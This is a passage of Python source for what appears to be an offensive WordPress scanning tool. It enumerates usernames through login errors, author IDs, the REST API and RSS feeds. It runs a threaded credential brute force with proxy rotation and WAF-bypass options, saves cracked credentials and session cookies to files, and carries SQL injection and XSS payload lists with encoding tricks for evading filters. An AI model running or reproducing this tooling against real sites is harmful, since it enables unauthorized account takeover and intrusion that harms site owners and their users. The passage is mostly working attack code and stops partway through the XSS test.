        """Advanced login page security testing"""
        self.print_test_header("Login Page Security", "Advanced testing of wp-login.php security")
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Test if login page exists with multiple attempts
        response = self.advanced_request(login_url, bypass_waf=True, retry_count=3)
        
        if not response:
            self.print_result("FAILED", "Login page not accessible after multiple attempts", login_url)
            return False
        
        if response.status_code == 200:
            self.print_result("SUCCESS", "Login page accessible", login_url)
            
            # Extract form details
            soup = BeautifulSoup(response.text, 'html.parser')
            form = soup.find('form', {'id': 'loginform'})
            
            if form:
                self.print_result("INFO", "Login form found with ID 'loginform'", login_url)
                
                # Check form fields
                fields = {}
                for input_tag in form.find_all('input'):
                    if input_tag.get('name'):
                        fields[input_tag.get('name')] = input_tag.get('type', 'text')
                
                required_fields = ['log', 'pwd', 'wp-submit']
                missing_fields = [field for field in required_fields if field not in fields]
                
                if missing_fields:
                    self.print_result("WARNING", f"Missing required fields: {missing_fields}", login_url)
                else:
                    self.print_result("SUCCESS", "All required login fields present", login_url,
                                    f"Fields: {', '.join(fields.keys())}")
            
            # Check for security features
            security_checks = [
                ('rememberme', 'Remember me checkbox', 'feature'),
                ('lostpassword', 'Lost password link', 'feature'),
                ('wp-submit', 'Login submit button', 'required'),
                ('redirect_to', 'Redirect parameter', 'feature'),
                ('testcookie', 'Test cookie check', 'security'),
                ('_wpnonce', 'WordPress nonce', 'security'),
                ('wp_nonce', 'WordPress nonce (alt)', 'security'),
            ]
            
            for element, description, check_type in security_checks:
                if element in response.text:
                    if check_type == 'security':
                        self.print_result("SUCCESS", f"Security feature found: {description}", login_url)
                    else:
                        self.print_result("INFO", f"Login feature found: {description}", login_url)
                else:
                    if check_type == 'security':
                        self.print_result("WARNING", f"Security feature missing: {description}", login_url)
            
            # Check for error message patterns (for username enumeration)
            error_patterns = [
                (r'class="(login_error|message)"', 'Error message container'),
                (r'ERROR:', 'Error text'),
                (r'Invalid username', 'Invalid username error'),
                (r'The password you entered', 'Wrong password error'),
                (r'Lost your password', 'Lost password link'),
                (r'Please try again', 'Generic error'),
            ]
            
            for pattern, description in error_patterns:
                if re.search(pattern, response.text, re.IGNORECASE):
                    self.print_result("INFO", f"Error pattern found: {description}", login_url)
            
            # Advanced brute force protection detection
            protection_indicators = [
                ('too many times', 'Rate limiting message'),
                ('locked', 'Account lock message'),
                ('try again', 'Retry message'),
                ('security', 'Security plugin message'),
                ('blocked', 'Blocked message'),
                ('captcha', 'CAPTCHA protection'),
                ('recaptcha', 'reCAPTCHA protection'),
                ('2fa', 'Two-factor authentication'),
                ('two-factor', 'Two-factor authentication'),
            ]
            
            protection_found = False
            for indicator, description in protection_indicators:
                if indicator in response.text.lower():
                    self.print_result("SUCCESS", f"Brute force protection: {description}", login_url)
                    protection_found = True
                    self.results["brute_force_results"]["rate_limiting"] = True
            
            if not protection_found:
                self.print_result("CRITICAL", "No brute force protection detected", login_url,
                                "CRITICAL: Site vulnerable to brute force attacks")
            
            # Check for WordPress security plugins
            security_plugins = [
                ('wordfence', 'Wordfence Security'),
                ('sucuri', 'Sucuri Security'),
                ('ithemes', 'iThemes Security'),
                ('all-in-one-wp-security', 'All In One WP Security'),
                ('bulletproof-security', 'BulletProof Security'),
                ('wp-security-audit-log', 'WP Security Audit Log'),
                ('security-ninja', 'Security Ninja'),
            ]
            
            for plugin_id, plugin_name in security_plugins:
                if plugin_id in response.text.lower():
                    self.print_result("INFO", f"Security plugin detected: {plugin_name}", login_url)
            
            return True
        else:
            self.print_result("WARNING", f"Login page returned status {response.status_code}", 
                            login_url, f"Response: {response.text[:100]}...")
            return False
    
    def username_enumeration_test(self):
        """Advanced username enumeration testing"""
        self.print_test_header("Username Enumeration", "Testing for username discovery vulnerabilities")
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Method 1: Check if login page reveals valid usernames
        self.print_result("INFO", "Testing username enumeration via error messages")
        
        # Test with invalid username
        test_usernames = [
            'nonexistentuser' + str(random.randint(10000, 99999)),
            'invaliduser' + str(random.randint(10000, 99999)),
            'testuser' + str(random.randint(10000, 99999))
        ]
        
        valid_username_patterns = []
        
        for test_user in test_usernames:
            test_data = {
                'log': test_user,
                'pwd': 'wrongpassword' + str(random.randint(10000, 99999)),
                'wp-submit': 'Log In',
                'redirect_to': self.base_url + self.wp_paths['admin']
            }
            
            response = self.advanced_request(login_url, method="POST", data=test_data, 
                                           bypass_waf=True, allow_redirects=False)
            
            if response:
                response_text = response.text.lower()
                
                # Check for specific error messages
                if 'invalid username' in response_text:
                    self.print_result("CRITICAL", 
                                    "Username enumeration vulnerability detected!",
                                    login_url,
                                    "Error message reveals if username is valid")
                    valid_username_patterns.append('invalid_username_error')
                    break
                
                if 'unknown email address' in response_text:
                    self.print_result("CRITICAL",
                                    "Email enumeration vulnerability detected!",
                                    login_url,
                                    "Error message reveals if email is registered")
                    valid_username_patterns.append('unknown_email_error')
                    break
        
        # Method 2: Author archive enumeration
        self.print_result("INFO", "Testing username enumeration via author archives")
        
        discovered_usernames = []
        for i in range(1, 11):  # Check first 10 author IDs
            author_url = f"{self.base_url}/?author={i}"
            response = self.advanced_request(author_url, allow_redirects=False, bypass_waf=True)
            
            if response and response.status_code == 301:
                location = response.headers.get('Location', '')
                if location and ('author' in location or 'user' in location):
                    # Extract username from URL
                    username = self.extract_username_from_url(location)
                    if username and username not in discovered_usernames:
                        discovered_usernames.append(username)
                        self.print_result("CRITICAL",
                                        f"User enumeration via author parameter: ID {i}",
                                        author_url,
                                        f"Username discovered: {username}")
        
        # Method 3: REST API user enumeration
        self.print_result("INFO", "Testing username enumeration via REST API")
        
        api_url = self.base_url + '/wp-json/wp/v2/users'
        response = self.advanced_request(api_url, bypass_waf=True)
        
        if response and response.status_code == 200:
            try:
                users = response.json()
                if isinstance(users, list):
                    api_usernames = []
                    for user in users[:10]:  # Limit to first 10
                        if 'slug' in user:
                            api_usernames.append(user['slug'])
                        elif 'name' in user:
                            api_usernames.append(user['name'])
                    
                    if api_usernames:
                        self.print_result("CRITICAL",
                                        f"User enumeration via REST API ({len(api_usernames)} users)",
                                        api_url,
                                        f"Usernames: {', '.join(api_usernames[:5])}")
                        discovered_usernames.extend(api_usernames)
            except:
                pass
        
        # Method 4: RSS feed enumeration
        self.print_result("INFO", "Testing username enumeration via RSS feeds")
        
        rss_urls = [
            f"{self.base_url}/feed/",
            f"{self.base_url}/comments/feed/",
            f"{self.base_url}/feed/rss/"
        ]
        
        for rss_url in rss_urls:
            response = self.advanced_request(rss_url, bypass_waf=True)
            if response and response.status_code == 200:
                # Look for author information
                author_patterns = [
                    r'<dc:creator>(.*?)</dc:creator>',
                    r'<author>(.*?)</author>',
                    r'<wp:author>(.*?)</wp:author>',
                    r'Posted by (.*?) on',
                ]
                
                for pattern in author_patterns:
                    matches = re.findall(pattern, response.text)
                    for match in matches:
                        if match and match not in discovered_usernames:
                            discovered_usernames.append(match)
                            self.print_result("WARNING",
                                            f"User found in RSS feed: {match}",
                                            rss_url,
                                            "User information exposed in RSS feed")
        
        # Update results
        if discovered_usernames:
            self.valid_usernames = list(set(discovered_usernames))
            self.results["wordpress_info"]["users"] = self.valid_usernames
            self.results["brute_force_results"]["valid_usernames_found"] = self.valid_usernames
            
            self.print_result("CRITICAL",
                             f"Total {len(self.valid_usernames)} usernames discovered via enumeration",
                             "",
                             f"Usernames: {', '.join(self.valid_usernames[:10])}")
            
            # Save discovered usernames to file
            self.save_discovered_usernames()
        else:
            self.print_result("SUCCESS", "No username enumeration vulnerabilities detected")
    
    def extract_username_from_url(self, url):
        """Extract username from WordPress URL"""
        patterns = [
            r'/author/([^/]+)/',
            r'/user/([^/]+)/',
            r'/users/([^/]+)/',
            r'/author=([^/&]+)',
            r'/user=([^/&]+)',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, url, re.IGNORECASE)
            if match:
                return match.group(1)
        
        return None
    
    def save_discovered_usernames(self):
        """Save discovered usernames to file"""
        if not self.valid_usernames:
            return
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        username_file = os.path.join(self.found_dir, f"discovered_usernames_{timestamp}.txt")
        
        try:
            with open(username_file, 'w', encoding='utf-8') as f:
                f.write(f"Discovered Usernames\n")
                f.write(f"Target: {self.base_url}\n")
                f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("=" * 50 + "\n\n")
                
                for i, username in enumerate(self.valid_usernames, 1):
                    f.write(f"{i}. {username}\n")
            
            self.print_result("SUCCESS", f"Discovered usernames saved: {username_file}")
            
        except Exception as e:
            self.print_result("WARNING", f"Error saving usernames: {str(e)}")
    
    def advanced_brute_force_attack(self, mode="both", specific_username=None, 
                                   specific_password=None, max_workers=10, 
                                   max_attempts=None, stop_on_success=True):
        """
        Advanced brute force attack with intelligent username/password testing
        
        Args:
            mode (str): "both", "username_only", "password_only", "single"
            specific_username (str): Specific username for password_only mode
            specific_password (str): Specific password for username_only mode
            max_workers (int): Number of concurrent threads
            max_attempts (int): Maximum number of attempts
            stop_on_success (bool): Stop after first successful login
        """
        self.print_test_header("Advanced Brute Force", 
                             "Intelligent brute force attack with username enumeration")
        
        # First, try to enumerate usernames if not already done
        if not self.valid_usernames and mode != "single":
            self.print_result("INFO", "Attempting username enumeration before brute force")
            self.username_enumeration_test()
        
        login_url = self.base_url + self.wp_paths['login']
        
        # Verify login page is accessible
        if not self.test_login_page_security():
            self.print_result("FAILED", "Cannot proceed with brute force - login page not accessible")
            return []
        
        # Generate test combinations based on mode
        test_combinations = []
        
        if mode == "both":
            # لیست یوزرنیم + لیست پسورد
            # Use discovered usernames if available, otherwise use wordlist
            usernames_to_test = self.valid_usernames if self.valid_usernames else self.username_list
            
            if not usernames_to_test:
                self.print_result("WARNING", "No usernames to test. Loading default wordlist.")
                self.load_wordlists()
                usernames_to_test = self.username_list
            
            for username in usernames_to_test:
                for password in self.password_list:
                    test_combinations.append((username, password, "both"))
            
            self.print_result("INFO", f"Mode: Username List ({len(usernames_to_test)}) + Password List ({len(self.password_list)})")
            
        elif mode == "username_only" and specific_password:
            # لیست یوزرنیم + پسورد مشخص
            # Use discovered usernames if available
            usernames_to_test = self.valid_usernames if self.valid_usernames else self.username_list
            
            for username in usernames_to_test:
                test_combinations.append((username, specific_password, "username_only"))
            
            self.print_result("INFO", f"Mode: Username List ({len(usernames_to_test)}) + Specific Password: {specific_password}")
            
        elif mode == "password_only" and specific_username:
            # یوزرنیم مشخص + لیست پسورد
            for password in self.password_list:
                test_combinations.append((specific_username, password, "password_only"))
            
            self.print_result("INFO", f"Mode: Specific Username: {specific_username} + Password List ({len(self.password_list)})")
            
        elif mode == "single" and specific_username and specific_password:
            # یوزرنیم مشخص + پسورد مشخص
            test_combinations.append((specific_username, specific_password, "single"))
            self.print_result("INFO", f"Mode: Single Credential: {specific_username}:{specific_password}")
            
        else:
            self.print_result("FAILED", f"Invalid mode or missing parameters: {mode}")
            print(f"{Fore.YELLOW}Available modes:{Style.RESET_ALL}")
            print(f"  both: Username list + Password list")
            print(f"  username_only: Username list + Specific password")
            print(f"  password_only: Specific username + Password list")
            print(f"  single: Single username + Single password")
            return []
        
        # Limit attempts if specified
        if max_attempts and len(test_combinations) > max_attempts:
            test_combinations = random.sample(test_combinations, max_attempts)
            self.print_result("INFO", f"Limited to {max_attempts} random attempts")
        
        total_tests = len(test_combinations)
        self.print_result("INFO", 
                         f"Total combinations to test: {total_tests:,}",
                         "", 
                         f"Mode: {mode}, Workers: {max_workers}")
        
        if total_tests == 0:
            self.print_result("WARNING", "No test combinations generated")
            return []
        
        # Progress tracking
        found_credentials = []
        valid_usernames_found = []
        tested = 0
        start_time = time.time()
        
        # Display progress bar
        print(f"\n{Fore.CYAN}[*] Starting advanced brute force attack...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}Progress:{Style.RESET_ALL}")
        
        # Thread worker function with advanced detection
        def test_worker(username, password, test_mode):
            try:
                # Rotate proxy if available
                if self.proxy_list:
                    self.session.proxies.update(self.rotate_proxy())
                
                # Get login page first to get nonce
                login_page = self.advanced_request(login_url, bypass_waf=True)
                if not login_page:
                    return "error", username, password, "Could not get login page"
                
                # Extract WordPress nonce
                nonce = self.extract_wp_nonce_advanced(login_page.text)
                
                # Extract redirect URL
                redirect_to = self.extract_redirect_url_advanced(login_page.text)
                
                # Prepare login data with all possible fields
                login_data = {
                    'log': username,
                    'pwd': password,
                    'wp-submit': 'Log In',
                    'redirect_to': redirect_to,
                    'testcookie': '1'
                }
                
                if nonce:
                    login_data['_wpnonce'] = nonce
                    login_data['wp_nonce'] = nonce
                
                # Add additional fields that might be expected
                login_data.update({
                    'rememberme': 'forever',
                    'action': 'login',
                    'user_login': username,
                    'user_pass': password
                })
                
                # Try login with different techniques
                login_attempts = [
                    {'headers': {'Referer': login_url}},
                    {'headers': {'Referer': self.base_url}},
                    {'headers': {}, 'allow_redirects': True},
                    {'headers': {}, 'allow_redirects': False}
                ]
                
                for attempt in login_attempts:
                    response = self.advanced_request(
                        login_url, 
                        method="POST", 
                        data=login_data, 
                        bypass_waf=True,
                        allow_redirects=attempt.get('allow_redirects', False),
                        headers=attempt.get('headers', {})
                    )
                    
                    if response:
                        # Check for successful login
                        if self.check_login_success_advanced(response, username):
                            cookies = self.session.cookies.get_dict()
                            return "success", username, password, cookies
                        
                        # Check for valid username (wrong password)
                        if self.check_valid_username(response, username):
                            return "valid_user", username, password, None
                
                return "failed", username, password, None
                    
            except Exception as e:
                return "error", username, password, str(e)
        
        # Execute with thread pool
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Submit all tasks
            future_to_cred = {
                executor.submit(test_worker, user, pwd, mode): (user, pwd, mode) 
                for user, pwd, mode in test_combinations
            }
            
            # Process results as they complete
            for future in as_completed(future_to_cred):
                tested += 1
                username, password, test_mode = future_to_cred[future]
                
                try:
                    result = future.result(timeout=30)
                    result_type = result[0]
                    
                    if result_type == "error":
                        error_msg = result[3]
                        self.print_result("WARNING", 
                                         f"Error testing {username}:{password}",
                                         "", f"Error: {error_msg[:50]}")
                    
                    elif result_type == "success":
                        username, password, cookies = result[1], result[2], result[3]
                        credential = f"{username}:{password}"
                        
                        self.print_result("CRITICAL",
                                         f"✅ LOGIN SUCCESSFUL: {credential}",
                                         login_url,
                                         "CRITICAL: Valid credentials found!")
                        
                        found_credentials.append({
                            'username': username,
                            'password': password,
                            'cookies': cookies,
                            'timestamp': datetime.now().isoformat(),
                            'url': login_url,
                            'mode': test_mode
                        })
                        
                        self.results["brute_force_results"]["successful_logins"].append(credential)
                        self.add_critical_issue(f"Valid credentials found: {credential}", login_url)
                        
                        if stop_on_success:
                            # Cancel remaining tasks
                            for f in future_to_cred:
                                f.cancel()
                            executor.shutdown(wait=False)
                            break
                    
                    elif result_type == "valid_user":
                        username, password = result[1], result[2]
                        
                        if username not in valid_usernames_found:
                            valid_usernames_found.append(username)
                            self.print_result("WARNING",
                                             f"⚠️ Valid username found: {username} (wrong password)",
                                             login_url,
                                             f"Username exists, password '{password}' is incorrect")
                            
                            # Add to valid usernames list
                            if username not in self.valid_usernames:
                                self.valid_usernames.append(username)
                    
                    else:  # Failed login
                        self.results["brute_force_results"]["failed_logins"] += 1
                
                except Exception as e:
                    self.print_result("WARNING", 
                                     f"Exception testing {username}:{password}",
                                     "", f"Exception: {str(e)[:50]}")
                
                # Update progress every 10 attempts
                if tested % 10 == 0 or tested == total_tests:
                    self.update_progress_advanced(tested, total_tests, len(found_credentials), 
                                                 len(valid_usernames_found), start_time)
        
        # Final progress update
        self.update_progress_advanced(tested, total_tests, len(found_credentials), 
                                     len(valid_usernames_found), start_time, final=True)
        
        # Update valid usernames in results
        if valid_usernames_found:
            self.results["wordpress_info"]["valid_usernames"] = list(set(valid_usernames_found))
            self.results["brute_force_results"]["valid_usernames_found"] = list(set(valid_usernames_found))
            
            # Save newly discovered valid usernames
            self.save_discovered_usernames()
        
        # Summary
        elapsed_time = time.time() - start_time
        self.results["brute_force_results"]["attempts"] = tested
        
        if found_credentials:
            self.print_result("CRITICAL",
                             f"Found {len(found_credentials)} valid credentials in {elapsed_time:.1f}s!",
                             "",
                             f"Tested {tested}/{total_tests} combinations ({tested/elapsed_time:.1f} req/sec)")
            
            # Display found credentials
            print(f"\n{Fore.RED}{'='*60}")
            print(f"🔥 CRITICAL FINDINGS - VALID CREDENTIALS")
            print(f"{'='*60}{Style.RESET_ALL}")
            
            for i, cred in enumerate(found_credentials, 1):
                print(f"{Fore.RED}{i}. {Fore.YELLOW}Username: {Fore.WHITE}{cred['username']}")
                print(f"   {Fore.YELLOW}Password: {Fore.WHITE}{cred['password']}")
                print(f"   {Fore.CYAN}URL: {Fore.WHITE}{cred['url']}")
                print(f"   {Fore.CYAN}Time: {Fore.WHITE}{cred['timestamp']}")
                print()
            
            # Save credentials to file
            self.save_found_credentials(found_credentials)
        
        if valid_usernames_found:
            print(f"\n{Fore.YELLOW}{'='*60}")
            print(f"⚠️ VALID USERNAMES FOUND (Wrong Password)")
            print(f"{'='*60}{Style.RESET_ALL}")
            
            for i, username in enumerate(valid_usernames_found[:10], 1):
                print(f"{Fore.YELLOW}{i}. {Fore.WHITE}{username}")
            
            if len(valid_usernames_found) > 10:
                print(f"{Fore.YELLOW}... and {len(valid_usernames_found) - 10} more{Style.RESET_ALL}")
        
        if not found_credentials and not valid_usernames_found:
            self.print_result("SUCCESS",
                             f"No valid credentials found in {elapsed_time:.1f}s",
                             "",
                             f"Tested {tested}/{total_tests} combinations")
        
        return found_credentials
    
    def extract_wp_nonce_advanced(self, html):
        """Advanced WordPress nonce extraction"""
        patterns = [
            r'name="_wpnonce" value="([a-f0-9]{10,})"',
            r'name="wp_nonce" value="([a-f0-9]{10,})"',
            r'id="_wpnonce" value="([^"]+)"',
            r'nonce=([a-f0-9]{10,})',
            r'"nonce":"([a-f0-9]{10,})"',
            r'ajax_nonce":"([a-f0-9]{10,})"',
            r'data-nonce="([a-f0-9]{10,})"',
            r'var wpApiSettings = {"nonce":"([a-f0-9]{10,})"',
            r'wp_rest_nonce":"([a-f0-9]{10,})"',
            r'_ajax_nonce":"([a-f0-9]{10,})"',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                nonce = match.group(1)
                if len(nonce) >= 10:  # Valid nonce length
                    return nonce
        
        # Try to find in hidden fields
        soup = BeautifulSoup(html, 'html.parser')
        for input_tag in soup.find_all('input', {'type': 'hidden'}):
            if 'nonce' in input_tag.get('name', '').lower() or 'nonce' in input_tag.get('id', '').lower():
                nonce = input_tag.get('value', '')
                if nonce and len(nonce) >= 10:
                    return nonce
        
        return None
    
    def extract_redirect_url_advanced(self, html):
        """Extract redirect URL from login form with multiple techniques"""
        patterns = [
            r'name="redirect_to" value="([^"]+)"',
            r'redirect_to=([^&\s]+)',
            r'redirect_to%5D=([^&\s]+)',
            r'<input[^>]*name="redirect_to"[^>]*value="([^"]+)"',
            r'redirect_to" value="([^"]+)"',
        ]
        
        for pattern in patterns:
            match = re.search(pattern, html, re.IGNORECASE)
            if match:
                redirect_url = match.group(1)
                # Ensure it's a full URL
                if not redirect_url.startswith(('http://', 'https://')):
                    # Check if it's relative
                    if redirect_url.startswith('/'):
                        redirect_url = self.base_url + redirect_url
                    else:
                        redirect_url = self.base_url + '/' + redirect_url
                return redirect_url
        
        # Default redirect to admin panel
        return self.base_url + self.wp_paths['admin']
    
    def check_login_success_advanced(self, response, username):
        """Advanced login success detection"""
        # Check response status
        if response.status_code in [200, 302, 301]:
            response_text = response.text.lower()
            response_url = response.url.lower()
            
            # Multiple success indicators
            success_indicators = [
                # URL indicators
                'wp-admin' in response_url,
                'dashboard' in response_url,
                'profile.php' in response_url,
                'admin.php' in response_url,
                
                # Content indicators
                'dashboard' in response_text,
                'wp-admin-bar' in response_text,
                'admin-menu' in response_text,
                'screen options' in response_text,
                'howdy' in response_text and username.lower() in response_text,
                'welcome to wordpress' in response_text,
                'logout' in response_text and 'wp-login.php' in response_text,
                
                # Admin features
                'post-new.php' in response_text,
                'edit.php' in response_text,
                'plugins.php' in response_text,
                'users.php' in response_text,
                
                # WordPress specific classes
                'class="wp-admin' in response_text,
                'id="wpadminbar' in response_text,
                'class="admin-bar' in response_text,
                
                # Meta tags
                'content="wordpress' in response_text,
                'generator" content="wordpress' in response_text,
            ]
            
            # Check headers
            if 'Location' in response.headers:
                location = response.headers['Location'].lower()
                if 'wp-admin' in location or 'dashboard' in location:
                    return True
            
            # Check cookies
            cookies = response.cookies
            if cookies:
                cookie_names = [cookie.name.lower() for cookie in cookies]
                if any('wordpress_logged_in' in name for name in cookie_names):
                    return True
                if any('wp-settings' in name for name in cookie_names):
                    return True
            
            # Check for any success indicator
            for indicator in success_indicators:
                if indicator:
                    return True
            
            # Check for redirect history
            if hasattr(response, 'history'):
                for resp in response.history:
                    if resp.status_code == 302 and 'wp-admin' in resp.headers.get('Location', ''):
                        return True
        
        return False
    
    def check_valid_username(self, response, username):
        """Check if username is valid (even with wrong password)"""
        response_text = response.text.lower()
        
        # Patterns that indicate username exists but password is wrong
        valid_username_indicators = [
            'the password you entered',
            'incorrect password',
            'wrong password',
            'is incorrect',
            'password is incorrect',
        ]
        
        # Patterns that indicate username doesn't exist
        invalid_username_indicators = [
            'invalid username',
            'unknown username',
            'no user found',
            'username does not exist',
            'user not found',
        ]
        
        # Check for valid username patterns
        for indicator in valid_username_indicators:
            if indicator in response_text:
                # Make sure it's not saying username is invalid
                for invalid_indicator in invalid_username_indicators:
                    if invalid_indicator in response_text:
                        return False
                return True
        
        # Special case: "Lost your password?" link often appears for valid users
        if 'lost your password' in response_text and 'invalid' not in response_text:
            # Check if it's offering password reset for this user
            if username.lower() in response_text:
                return True
        
        return False
    
    def update_progress_advanced(self, current, total, found_creds, valid_users, start_time, final=False):
        """Update progress display with advanced information"""
        progress = (current / total) * 100
        elapsed = time.time() - start_time
        speed = current / elapsed if elapsed > 0 else 0
        
        # Progress bar
        bar_length = 40
        filled_length = int(bar_length * current // total)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        if final:
            end_char = "\n"
        else:
            end_char = "\r"
        
        print(f"  {Fore.CYAN}[{bar}] {progress:5.1f}% | "
              f"{Fore.YELLOW}{current:,}/{total:,} | "
              f"{Fore.GREEN}{speed:.1f} req/sec | "
              f"{Fore.RED}✅ Found: {found_creds} | "
              f"{Fore.YELLOW}⚠️ Valid Users: {valid_users}{Style.RESET_ALL}", 
              end=end_char, flush=True)
    
    def save_found_credentials(self, credentials):
        """Save found credentials to file"""
        if not credentials:
            return
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        creds_file = os.path.join(self.found_dir, f"found_credentials_{timestamp}.txt")
        
        try:
            with open(creds_file, 'w', encoding='utf-8') as f:
                f.write(f"WordPress Credentials Found\n")
                f.write(f"Target: {self.base_url}\n")
                f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Total Found: {len(credentials)}\n")
                f.write("=" * 60 + "\n\n")
                
                for i, cred in enumerate(credentials, 1):
                    f.write(f"[{i}] Username: {cred['username']}\n")
                    f.write(f"    Password: {cred['password']}\n")
                    f.write(f"    Found at: {cred['timestamp']}\n")
                    f.write(f"    Login URL: {cred['url']}\n")
                    if cred.get('cookies'):
                        f.write(f"    Cookies: {len(cred['cookies'])} cookies found\n")
                    f.write(f"    Mode: {cred.get('mode', 'unknown')}\n")
                    f.write(f"-" * 40 + "\n")
            
            self.print_result("SUCCESS",
                             f"Credentials saved to: {creds_file}",
                             "",
                             f"Total credentials: {len(credentials)}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error saving credentials: {str(e)}")
    
    def advanced_sql_injection_test(self):
        """Advanced SQL Injection testing with multiple bypass techniques"""
        self.print_test_header("Advanced SQL Injection", "Testing with multiple bypass techniques and WAF evasion")
        
        # Load SQLi payloads
        sqli_payloads = self.load_sqli_payloads()
        
        # Test endpoints
        test_endpoints = [
            self.base_url + '/',
            self.base_url + '/index.php',
            self.base_url + '/?p=1',
            self.base_url + '/?page_id=1',
            self.base_url + '/wp-content/themes/twentytwentyone/index.php',
        ]
        
        # Test parameters
        test_params = ['id', 'post', 'page', 'cat', 'category', 'user', 'author', 
                      's', 'search', 'q', 'query', 'tag', 'taxonomy']
        
        vulnerabilities_found = 0
        
        for endpoint in test_endpoints:
            for param in test_params:
                self.print_result("INFO", f"Testing parameter: {param} on {endpoint}")
                
                # Test different payload categories
                payload_categories = [
                    ('Error Based', sqli_payloads['error_based'][:5]),
                    ('Union Based', sqli_payloads['union_based'][:5]),
                    ('Time Based', sqli_payloads['time_based'][:3]),
                    ('Boolean Based', sqli_payloads['boolean_based'][:3]),
                    ('WAF Bypass', sqli_payloads['waf_bypass'][:5]),
                ]
                
                for category_name, payloads in payload_categories:
                    for payload in payloads:
                        test_url = f"{endpoint}?{param}={urllib.parse.quote(payload)}"
                        
                        # Time-based detection
                        if 'sleep' in payload.lower() or 'waitfor' in payload.lower():
                            start_time = time.time()
                            response = self.advanced_request(test_url, timeout=10, bypass_waf=True)
                            response_time = time.time() - start_time
                            
                            if response:
                                if response_time > 5:
                                    self.print_result("CRITICAL",
                                                     f"Time-based SQL Injection in '{param}' ({category_name})",
                                                     test_url,
                                                     f"Response time: {response_time:.2f}s | Payload: {payload}")
                                    self.add_critical_issue(f"SQLi (Time-based) in parameter '{param}'", test_url)
                                    vulnerabilities_found += 1
                                    break
                        
                        # Error/Union/Boolean based detection
                        else:
                            response = self.advanced_request(test_url, timeout=5, bypass_waf=True)
                            
                            if response and response.status_code == 200:
                                # Check for error messages
                                error_indicators = [
                                    'SQL syntax', 'MySQL', 'Database', 'Query failed',
                                    'Syntax error', 'mysql_fetch', 'mysqli_fetch',
                                    'pg_fetch', 'ORA-', 'Microsoft OLE DB',
                                    'ODBC Driver', 'PostgreSQL', 'SQLite',
                                    'You have an error in your SQL syntax',
                                    'Warning: mysqli', 'Unclosed quotation mark',
                                    'Division by zero', 'Invalid parameter',
                                ]
                                
                                for error in error_indicators:
                                    if error in response.text:
                                        self.print_result("CRITICAL", 
                                                        f"SQL Injection in '{param}' ({category_name})",
                                                        test_url,
                                                        f"Error: {error} | Payload: {payload}")
                                        self.add_critical_issue(f"SQLi (Error-based) in parameter '{param}'", test_url)
                                        vulnerabilities_found += 1
                                        return True
                                
                                # Check for union injection results
                                if 'union' in payload.lower():
                                    # Look for numbers 1-10 in response (common union test)
                                    if any(str(i) in response.text for i in range(1, 11)):
                                        self.print_result("CRITICAL",
                                                         f"Union-based SQL Injection in '{param}'",
                                                         test_url,
                                                         f"Payload: {payload}")
                                        self.add_critical_issue(f"SQLi (Union-based) in parameter '{param}'", test_url)
                                        vulnerabilities_found += 1
                                        return True
        
        if vulnerabilities_found == 0:
            self.print_result("SUCCESS", "No SQL Injection vulnerabilities detected")
            return False
        
        return True
    
    def load_sqli_payloads(self):
        """Load SQL injection payloads categorized by type"""
        return {
            'error_based': [
                "'",
                "' OR '1'='1",
                "' AND ExtractValue(1,CONCAT(0x7e,version()))--",
                "' AND UpdateXML(1,CONCAT(0x7e,version()),1)--",
                "' OR IF(1=1,1,(SELECT 1 UNION SELECT 2))--",
            ],
            'union_based': [
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT 1,2,3--",
                "' UNION SELECT @@version,user(),database()--",
                "' UNION SELECT table_name,column_name FROM information_schema.columns--",
            ],
            'time_based': [
                "' AND SLEEP(5)--",
                "' OR SLEEP(5)--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "'; WAITFOR DELAY '00:00:05'--",
                "' AND pg_sleep(5)--",
            ],
            'boolean_based': [
                "' AND 1=1--",
                "' AND 1=2--",
                "' OR IF(1=1,1,0)--",
                "' AND ASCII(SUBSTRING((SELECT user()),1,1))>0--",
            ],
            'waf_bypass': [
                "'/*!50000OR*/'1'='1",
                "'/**/OR/**/'1'='1",
                "'%0AOR%0A'1'='1",
                "'%09OR%09'1'='1",
                "'\nOR\n'1'='1",
                "'\tOR\t'1'='1",
                "'\rOR\r'1'='1",
                "'/*!50000OR*/'1'='1'/*",
                "'/**/OR/**/'1'='1'/**/--",
                "%27%20OR%20%271%27%3D%271",
                "%2527%2520OR%2520%25271%2527%253D%25271",
                "%u0027%u0020OR%u0020%u00271%u0027%u003D%u00271",
            ]
        }
    
    def advanced_xss_test(self):
        """Advanced XSS testing with multiple bypass techniques"""
        self.print_test_header("Advanced XSS Testing", "Testing with multiple bypass techniques and contexts")
        
        # Load XSS payloads
        xss_payloads = self.load_xss_payloads()
        
        # Test parameters in different contexts
        test_params = [
            ('reflected', ['q', 'search', 's', 'query', 'keyword']),
            ('stored', ['comment', 'message', 'name', 'email', 'subject']),
            ('dom', ['redirect', 'url', 'return', 'next', 'location']),
        ]
        
        vulnerabilities_found = 0
        
        for context, params in test_params:
            for param in params:
                self.print_result("INFO", f"Testing {context} XSS in parameter: {param}")
                
                # Test different payload categories
                payload_categories = [
                    ('Basic', xss_payloads['basic'][:3]),
                    ('Event Handlers', xss_payloads['event_handlers'][:3]),
                    ('JavaScript URI', xss_payloads['javascript_uri'][:2]),
                    ('SVG', xss_payloads['svg'][:2]),
                    ('Bypass', xss_payloads['bypass'][:3]),
                ]
                
                for category_name, payloads in payload_categories:
                    for payload in payloads:
                        test_url = f"{self.base_url}/?{param}={urllib.parse.quote(payload)}"
                        response = self.advanced_request(test_url, timeout=5, bypass_waf=True)
                        
                        if response and response.status_code == 200:
                            # Check if payload is reflected
                            if payload in response.text:
                                self.print_result("CRITICAL",
                                                 f"Reflected XSS in '{param}' ({category_name})",
                                                 test_url,
